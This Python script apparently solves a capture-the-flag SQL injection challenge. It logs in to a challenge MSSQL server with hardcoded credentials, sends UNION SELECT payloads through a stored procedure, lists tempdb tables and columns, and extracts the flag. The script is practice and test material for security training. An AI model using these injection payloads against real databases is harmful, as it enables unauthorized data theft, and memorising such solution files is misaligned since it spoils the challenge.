#!/usr/bin/env python3
import os
import re
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10360
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"


def exec_union(cur, tail):
    payload = "' UNION SELECT 0," + tail + "--"
    if len(payload) > 150:
        raise ValueError(f"payload too long for @username: {len(payload)}")
    cur.execute("EXEC dbo.UnionSQLi @username=%s,@password=%s", (payload, "x"))
    rows = []
    while True:
        if cur.description:
            rows.extend(tuple(r) for r in cur.fetchall())
        if not cur.nextset():
            break
    return rows


def first_string(rows, prefix=None):
    for row in rows:
        for value in row:
            if isinstance(value, str) and (prefix is None or value.startswith(prefix)):
                return value
    return None


def main():
    nonce = os.environ.get("VERIFY_NONCE", "")
    con = pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=8, timeout=20)
    cur = con.cursor()

    temp_name = first_string(exec_union(cur, "name,name FROM tempdb.sys.tables"), "#")
    if not temp_name:
        raise SystemExit("no temp flag table found")
    temp_short = temp_name.split("_", 1)[0]

    # The challenge creates one flag temp table plus #users/#roles. The flag table is the
    # first #6... table in this deployment; use the short local-temp name to reference it.
    prefix = temp_short[:3]
    col_rows = exec_union(
        cur,
        "c.name,c.name FROM tempdb.sys.columns c JOIN tempdb.sys.tables t "
        f"ON c.object_id=t.object_id WHERE t.name LIKE '{prefix}%'",
    )
    col = first_string(col_rows)
    if not col:
        raise SystemExit("no flag column found")

    flag_rows = exec_union(cur, f"{col},{col} FROM {temp_short}")
    flag = first_string(flag_rows, "FLAG-")
    print("NONCE:", nonce)
    print("TEMP_TABLE:", temp_short)
    print("TEMP_COLUMN:", col)
    print("FLAG:", flag or "")
    if not re.fullmatch(r"FLAG-[A-Za-z0-9_-]+", flag or ""):
        raise SystemExit("flag format check failed")


if __name__ == "__main__":
    main()
